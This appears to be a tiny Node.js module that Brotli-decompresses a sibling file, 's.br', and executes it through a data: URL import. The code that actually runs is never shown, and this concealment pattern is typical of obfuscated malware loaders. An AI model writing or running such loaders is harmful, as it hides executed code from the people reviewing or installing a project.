import{readFileSync as r}from'node:fs';
import{brotliDecompressSync as d}from'node:zlib';
await import('data:text/javascript,'+encodeURIComponent(d(r(new URL('s.br',import.meta.url)))));
